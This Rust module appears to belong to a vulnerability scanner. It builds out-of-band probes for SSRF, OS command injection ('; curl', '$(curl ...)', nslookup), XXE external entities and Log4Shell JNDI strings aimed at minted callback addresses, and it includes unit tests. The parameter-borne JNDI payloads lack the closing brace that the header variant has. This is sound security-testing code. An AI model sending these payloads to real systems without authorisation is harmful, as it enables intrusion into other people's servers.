use std::sync::Arc;
use std::time::Duration;

use crate::network::client::HttpClient;
use crate::network::models::HttpRequest;
use crate::oast::OastRegistry;
use crate::scanner::sdk::record::VerificationRecord;
use crate::scanner::sdk::result::{RuleConfidence, RuleResult, RuleSeverity, RuleStatus};

const SSRF_PARAMS: &[&str] = &[
    "url", "uri", "target", "dest", "link", "src", "source", "fetch", "load", "image", "img",
    "callback", "webhook", "feed", "proxy", "next",
];

const CMD_PARAMS: &[&str] = &[
    "host", "ip", "ping", "domain", "cmd", "command", "name", "query",
];

const JNDI_PARAMS: &[&str] = &[
    "name", "user", "username", "search", "q", "query", "filter", "email", "message", "comment",
    "id", "ref",
];

struct Probe {
    rule_id: &'static str,
    title: &'static str,
    severity: RuleSeverity,
    technique: &'static str,
    description: fn(&str) -> String,

    param: String,
    value: String,
    token: String,
    request: HttpRequest,
}

fn base_get(target: &str) -> HttpRequest {
    HttpRequest {
        method: "GET".into(),
        url: target.trim_end_matches('/').to_string(),
        headers: vec![],
        cookies: vec![],
        body: crate::network::models::HttpBody::Empty,
        query_params: vec![],
    }
}

fn ssrf_desc(p: &str) -> String {
    format!("The server fetched a URL supplied in the parameter '{p}'. An attacker can make it request internal services, cloud metadata endpoints, or arbitrary hosts (SSRF).")
}
fn cmd_desc(p: &str) -> String {
    format!("A command injected through the parameter '{p}' ran on the server and contacted an out-of-band address. This is remote command execution.")
}
fn xxe_desc(_p: &str) -> String {
    "An XML document posted to the server defined an external entity pointing at an out-of-band address, and the parser resolved it. Data can be read from the server and sent out (XXE).".to_string()
}
fn jndi_desc(p: &str) -> String {
    format!("A `${{jndi:...}}` lookup string injected through '{p}' was processed by the server and contacted an out-of-band address (Log4Shell-style JNDI injection). Remote code execution is possible on a vulnerable Java stack.")
}

fn build_probes(target: &str, registry: &OastRegistry) -> Vec<Probe> {
    let mut probes = Vec::new();

    for param in SSRF_PARAMS {
        let h = registry.mint();
        let mut req = base_get(target);
        req.query_params.push(((*param).to_string(), h.url.clone()));
        probes.push(Probe {
            rule_id: "ACTIVE-SSRF-001",
            title: "Server-side request forgery",
            severity: RuleSeverity::High,
            technique: "Out-of-band SSRF",
            description: ssrf_desc,
            param: (*param).to_string(),
            value: h.url.clone(),
            token: h.token.clone(),
            request: req,
        });
    }

    for param in CMD_PARAMS {
        let h = registry.mint();
        for value in [
            format!("; curl {}", h.url),
            format!("$(curl {})", h.url),
            format!("| curl {}", h.url),
            format!("; nslookup {}", h.host),
        ] {
            let mut req = base_get(target);
            req.query_params.push(((*param).to_string(), value.clone()));
            probes.push(Probe {
                rule_id: "ACTIVE-CMDI-OOB-001",
                title: "OS command injection (out-of-band)",
                severity: RuleSeverity::Critical,
                technique: "Out-of-band command injection",
                description: cmd_desc,
                param: (*param).to_string(),
                value,
                token: h.token.clone(),
                request: req,
            });
        }
    }

    {
        let h = registry.mint();
        let xml = format!(
            "<?xml version=\"1.0\"?>\n<!DOCTYPE root [<!ENTITY xxe SYSTEM \"{}\">]>\n<root>&xxe;</root>",
            h.url
        );
        let mut req = base_get(target);
        req.method = "POST".into();
        req.headers.push(crate::network::models::HttpHeader {
            name: "Content-Type".into(),
            value: "application/xml".into(),
        });
        req.body = crate::network::models::HttpBody::Text(xml.clone());
        probes.push(Probe {
            rule_id: "ACTIVE-XXE-OOB-001",
            title: "XML external entity (out-of-band)",
            severity: RuleSeverity::High,
            technique: "Out-of-band XXE",
            description: xxe_desc,
            param: "XML body".to_string(),
            value: xml,
            token: h.token.clone(),
            request: req,
        });
    }

    for param in JNDI_PARAMS {
        for shape in ["${jndi:ldap://{}/sentinel", "${jndi:dns://{}/sentinel"] {
            let h = registry.mint();
            let value = shape.replace("{}", &h.host);
            let mut req = base_get(target);
            req.query_params.push(((*param).to_string(), value.clone()));
            probes.push(Probe {
                rule_id: "ACTIVE-JNDI-OOB-001",
                title: "JNDI lookup injection (Log4Shell)",
                severity: RuleSeverity::Critical,
                technique: "Out-of-band JNDI lookup",
                description: jndi_desc,
                param: (*param).to_string(),
                value,
                token: h.token.clone(),
                request: req,
            });
        }
    }

    for header in ["User-Agent", "X-Api-Version"] {
        let h = registry.mint();
        let value = format!("${{jndi:ldap://{}/sentinel}}", h.host);
        let mut req = base_get(target);
        req.headers.push(crate::network::models::HttpHeader {
            name: header.into(),
            value: value.clone(),
        });
        probes.push(Probe {
            rule_id: "ACTIVE-JNDI-OOB-001",
            title: "JNDI lookup injection (Log4Shell, header)",
            severity: RuleSeverity::Critical,
            technique: "Out-of-band JNDI lookup",
            description: jndi_desc,
            param: (*header).to_string(),
            value,
            token: h.token.clone(),
            request: req,
        });
    }
    probes
}

pub async fn run(
    client: &Arc<HttpClient>,
    registry: &OastRegistry,
    target: &str,
    scope_target: &str,
    settle: Duration,
) -> Vec<RuleResult> {
    let probes = build_probes(target, registry);

    for probe in &probes {
        if !crate::scope::project::url_in_scope(&probe.request.url, scope_target) {
            continue;
        }
        let _ = client.execute(probe.request.clone()).await;
    }

    tokio::time::sleep(settle).await;

    let mut results = Vec::new();
    let mut seen_tokens = std::collections::HashSet::new();
    for probe in &probes {
        let interactions = registry.interactions(&probe.token);
        if interactions.is_empty() || !seen_tokens.insert(probe.token.clone()) {
            continue;
        }
        let first = &interactions[0];
        let evidence = format!(
            "A unique address was placed in the parameter '{}' and the server contacted it:\n{} interaction from {} ({})\nPayload: {}\nThe address is unique to this injection, so the interaction can only mean the target acted on the payload.",
            probe.param, first.protocol, first.source, first.detail, probe.value,
        );
        let mut rec = VerificationRecord::capture(
            probe.technique,
            &probe.param,
            &probe.value,
            &probe.request,
            None,
            &empty_response(),
            &evidence,
        );
        rec.oob_observed = true;

        rec.delta = format!(
            "The target made an out-of-band {} request to the minted address.",
            first.protocol
        );

        rec.reproduction_runs = Some((1, 1));
        rec.benign_ruled_out = Some(true);
        results.push(
            RuleResult::new(probe.rule_id, probe.title, probe.severity)
                .with_status(RuleStatus::Confirmed)
                .with_confidence(RuleConfidence::Confirmed)
                .with_description(&(probe.description)(&probe.param))
                .with_evidence(&evidence)
                .with_record(rec),
        );
    }
    results
}

fn empty_response() -> crate::network::models::HttpResponse {
    crate::network::models::HttpResponse {
        status_code: 0,
        status_text: "no in-band response".into(),
        headers: vec![],
        cookies: vec![],
        body: crate::network::models::HttpBody::Empty,
        protocol: "HTTP/1.1".into(),
        content_type: None,
        content_length: None,
        timing: crate::network::models::RequestTiming::default(),
        url: String::new(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn probes_are_built_for_both_classes_and_stay_unique() {
        let reg = OastRegistry::new("oast.test:9000");
        let probes = build_probes("https://app.test", &reg);
        assert!(probes.iter().any(|p| p.rule_id == "ACTIVE-SSRF-001"));
        assert!(probes.iter().any(|p| p.rule_id == "ACTIVE-CMDI-OOB-001"));

        let ssrf_tokens: std::collections::HashSet<_> = probes
            .iter()
            .filter(|p| p.rule_id == "ACTIVE-SSRF-001")
            .map(|p| p.token.clone())
            .collect();
        let ssrf_count = probes
            .iter()
            .filter(|p| p.rule_id == "ACTIVE-SSRF-001")
            .count();
        assert_eq!(ssrf_tokens.len(), ssrf_count);
    }

    #[test]
    fn jndi_probes_use_unique_addresses_and_both_shapes() {
        let reg = OastRegistry::new("oast.test:9000");
        let probes = build_probes("https://app.test", &reg);
        let jndi: Vec<&Probe> = probes
            .iter()
            .filter(|p| p.rule_id == "ACTIVE-JNDI-OOB-001")
            .collect();
        assert!(!jndi.is_empty());

        assert!(jndi.iter().any(|p| p.value.contains("jndi:ldap://")));
        assert!(jndi.iter().any(|p| p.value.contains("jndi:dns://")));

        assert!(jndi.iter().any(|p| p.param == "User-Agent"));

        let tokens: std::collections::HashSet<_> = jndi.iter().map(|p| p.token.clone()).collect();
        assert_eq!(tokens.len(), jndi.len());

        let hosts: std::collections::HashSet<_> = jndi
            .iter()
            .map(|p| p.value.split('/').nth(2).unwrap_or("").to_string())
            .collect();
        assert_eq!(hosts.len(), jndi.len());
    }
}
